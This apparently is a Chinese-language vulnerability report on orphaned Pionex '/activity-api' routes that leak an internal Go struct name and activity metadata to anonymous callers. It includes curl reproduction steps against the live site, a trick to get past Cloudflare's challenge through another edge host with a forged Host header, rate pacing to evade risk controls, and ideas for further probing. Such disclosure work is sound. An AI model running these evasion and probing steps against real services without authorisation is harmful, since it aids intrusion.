# Pionex 遗留 activity-api 孤儿路由：匿名回显内部结构体（RankingReq）

## 0. 一句话结论

旧版 pay 前端 SDK 使用的 `/activity-api/*` 路由在当前构建中已从客户端完全移除，但服务端仍然注册，
匿名即可进入 Go/Gin handler：`rank` 缺参时原样回显内部结构体名 `RankingReq` 与必填字段，
`common` 根路由返回活动公开元数据。写路径有 accessToken 门禁，客户端指定主体被忽略。

等级：low（内部实现信息泄露，无用户数据、无 IDOR、无写入）。

## 1. 前置条件

- 目标：`www.pionex.com` / `accounts.pionex.com` 业务面，实际经由 CDN 边缘回源：
  `br.pionex.com` → CloudFront（EZE50-P6）→ Apache APISIX/3.13.0 → Envoy → Go 后端。
  `x-envoy-upstream-service-time` 响应头可证明是真回源，不是边缘静态伪造。
- **必须带 `Host: www.pionex.com`**。直连 `https://www.pionex.com/...` 会触发 Cloudflare 托管质询
  （中间盒 403/JS 挑战），拿不到后端响应。
- 无需任何 Cookie / Authorization / token / Referer。
- 节流：单线程，≤1 req/3s，避免触发边缘风控。

## 2. 前端取证：为什么叫“孤儿路由”

旧构建 `main.20260922.455` 中包含 `/activity-api/{activity}/rank` 与 `/activity-api/common/{activity}/`。
当前构建：

- www `main.20261110.2495` 中 `"/activity-api/common/"` 出现次数 = **0**；
- `"/activity-api/"` 仅剩 4 处（`activity_banner` / `trade_compete` 一类仍在用的接口）。

即客户端已废弃该 SDK 路径，服务端未清理 = 攻击面只存在于 HTTP 层，前端完全看不到。

```bash
curl -sS "https://www.pionex.com/" | grep -oE 'main\.[0-9.]+' | head -3
# 取到 main.20261110.2495 一类的构建号，再下载对应 js 统计字符串出现次数
```

## 3. 核心复现：rank 路由回显内部结构体

```bash
curl -sS --resolve br.pionex.com:443:<EDGE_IP> \
  "https://br.pionex.com/activity-api/zzprobe17143/rank" \
  -H "Host: www.pionex.com" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -H "Connection: close"
```

实际响应（HTTP/1.1 400，229B）：

```json
{"code":403,"reason":"","message":"Key: 'RankingReq.RankType' Error:Field validation for 'RankType' failed on the 'required' tag\nKey: 'RankingReq.TopN' Error:Field validation for 'TopN' failed on the 'required' tag","data":null}
```

判据：

1. 状态码 400，但业务码 403，`message` 是 **validator 原始文案**而不是统一错误页；
2. 文案里带 **结构体名 `RankingReq` + 字段名 `RankType` / `TopN` + `required` 标签**
   —— 这是 Go + gin binding 未做错误脱敏的典型特征；
3. `activity` 段填任意随机串（本环境 `zzprobe17143`）都能命中同一 handler，
   说明是通配路由，不需要先枚举真实活动 key。

## 4. 同族 common 根路由：匿名元数据

```bash
curl -sS --resolve br.pionex.com:443:<EDGE_IP> \
  "https://br.pionex.com/activity-api/common/Memory-2607/" \
  -H "Host: www.pionex.com"
```

实际响应（HTTP/1.1 200，458B，节选）：

```json
{"code":0,"reason":"","message":"ok","data":{
  "activity":{"activity_key":"Memory-2607","activity_name":"存储板块交易活动2607","activity_type":2,...},
  "apply_at":0,"apply_count":0,
  "referral_by":"","referral_code":""
}}
```

`referral_by` / `referral_code` 这类**用户维度字段位**存在但匿名时置空，
说明该 handler 在同一响应里预留了带身份的分支——但见 §5，客户端指定的身份不被采纳。

## 5. 负向对照：无 IDOR（必做，别漏）

```bash
# 基线
curl -sS ... "https://br.pionex.com/activity-api/common/Memory-2607/" -H "Host: www.pionex.com" | sha256sum
# 指定主体（两种常见参数名都试）
curl -sS ... "https://br.pionex.com/activity-api/common/Memory-2607/?uid=2147483646"        -H "Host: www.pionex.com" | sha256sum
curl -sS ... "https://br.pionex.com/activity-api/common/Memory-2607/?account=zz-probe-17143@example.invalid" -H "Host: www.pionex.com" | sha256sum
```

三份响应的 `sha256[:16]` 完全相同（本环境 `18f35247b69f7aac`，458B），
即 `uid` / `account` 参数被服务端忽略，身份只从 accessToken 取 → **不是 IDOR**，到此为止。

## 6. 写路径鉴权在位

```bash
curl -sS -X POST --resolve br.pionex.com:443:<EDGE_IP> \
  "https://br.pionex.com/activity-api/common/Memory-2607/" \
  -H "Host: www.pionex.com" -H "Content-Length: 0"
```

实际响应（HTTP/1.1 400，70B）：

```json
{"code":400,"reason":"","message":"accessToken not found","data":null}
```

GET 匿名可读、POST 强制 accessToken → 该面没有未授权写入，别再往写/越权方向投入。

## 7. 影响与后续可利用点

- 泄露：内部 handler 结构体名、字段名、必填校验规则、活动元数据 schema
  （`activity_key` / `activity_name` / `activity_type` / `apply_*` / `referral_*`）。
- 不泄露：任何用户数据、余额、订单、私钥。
- 后续可用：`RankingReq` 的字段名可直接用于构造 `RankType` / `TopN` 合法值，
  探测 rank 返回体是否含真实用户名/持仓排行（本环境未继续，属下一步待验证）；
  同类“前端删干净但服务端仍在”的陈旧前缀，可按同法从前端历史构建里挖出来再打。

## 8. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| Cloudflare 质询页 / 403 HTML | 没带 `Host: www.pionex.com`，或直接打了 www 而不是 br 边缘 |
| 404 / SPA 首页 | 边缘未回源，或该 handler 已被下线 |
| 400 但无 `Key: '...'` 文案 | 命中的是别的统一错误中间件，不是 gin binding |
| 429 / 连接重置 | 请求过快，降低到 ≤1 req/3s 重试 |

## 9. 产物

原始响应与矩阵：`matrix.jsonl`、`paths.jsonl`、`SUMMARY.md`（任务目录内），
每条含完整请求行 + 状态码 + 字节数 + sha256，可逐条复算。
